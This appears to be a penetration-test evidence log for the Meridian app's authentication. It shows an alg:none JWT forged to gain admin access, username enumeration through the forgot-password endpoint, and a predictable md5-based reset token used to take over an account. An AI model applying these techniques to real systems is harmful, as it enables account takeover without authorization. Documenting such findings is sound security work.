# Part 1 evidence — Meridian authentication

```

========================================================================
STEP 1 — a real token (jdoe / Client1234!)
========================================================================
POST /api/token/  -> 200
header : {"alg":"HS256","typ":"JWT"}
payload: {"user":"jdoe","is_staff":false,"exp":1796339245}
signature present: True

========================================================================
STEP 2-3 — forge alg:none token as admin, call /api/whoami/
========================================================================
forged token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4iLCJpc19zdGFmZiI6dHJ1ZSwiZXhwIjo5OTk5OTk5OTk5fQ.
GET /api/whoami/ (Bearer forged) -> 200
{"user": "admin", "is_staff": true}
>>> SUCCESS: accepted as admin without the key

========================================================================
STEP 4 — username enumeration via /auth/forgot/
========================================================================
  jdoe       -> 200  {"detail": "A reset token has been generated.", "username": "jdoe", "r
  admin      -> 200  {"detail": "A reset token has been generated.", "username": "admin", "
  rmasri     -> 200  {"detail": "A reset token has been generated.", "username": "rmasri", 
  tokafor    -> 200  {"detail": "A reset token has been generated.", "username": "tokafor",
  mkhoury    -> 404  {"detail": "No account found for mkhoury."}
  nope_zzz   -> 404  {"detail": "No account found for nope_zzz."}
  ghost      -> 404  {"detail": "No account found for ghost."}
  testuser   -> 404  {"detail": "No account found for testuser."}
  root       -> 404  {"detail": "No account found for root."}
  jane       -> 404  {"detail": "No account found for jane."}
>>> real accounts (answer differs for real vs made-up): ['jdoe', 'admin', 'rmasri', 'tokafor']

========================================================================
STEP 5 — compute reset token = md5(username + 'reset')[:8]
========================================================================
  jdoe  : served=e66c883e  computed=e66c883e  MATCH
  admin : served=2e517dd9  computed=2e517dd9  MATCH

Reset jdoe with the COMPUTED token e66c883e (never asked for it):
POST /auth/reset/ -> 200  {"detail": "password reset", "username": "jdoe"}
login jdoe with new password -> 200  got a token
restored jdoe's password to Client1234!
```
